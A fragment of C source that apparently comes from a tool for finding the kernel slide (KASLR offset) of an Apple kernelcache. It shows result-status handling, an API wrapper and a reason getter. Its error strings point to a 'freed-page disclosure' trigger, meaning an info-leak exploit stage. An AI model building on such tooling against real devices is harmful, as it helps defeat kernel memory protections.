		status = KSLideStatusPass;
	} else if (kslide_kc_unusable) {
		snprintf(g_reason, sizeof g_reason, "%s",
		         "kernelcache is missing, malformed, or not the running build");
		status = KSLideStatusKernelcacheUnavailable;
	} else if (g_trigger_unavailable) {
		snprintf(g_reason, sizeof g_reason, "%s",
		         "freed-page disclosure stopped returning pages");
		status = KSLideStatusTriggerUnavailable;
	} else if (rc == 1) {
		snprintf(g_reason, sizeof g_reason, "%s",
		         "no unambiguous slide within the time budget");
		status = KSLideStatusNotFound;
	} else {
		snprintf(g_reason, sizeof g_reason, "%s", "resolver setup failed");
		status = KSLideStatusError;
	}
	resolver_release();
	g_log_callback = NULL;
	g_log_context = NULL;
	return status;
}

KSLideStatus kslide_resolve(const char *kernelcachePath,
                            const char *writableDirectory,
                            unsigned timeoutSeconds,
                            KSLideLogCallback callback,
                            void *callbackContext,
                            KSLideResult *result)
{
	return kslide_resolve_ex(kernelcachePath, writableDirectory,
	                         timeoutSeconds, NULL, callback, callbackContext,
	                         result);
}

const char *kslide_last_reason(void)
{
	return g_reason;
}
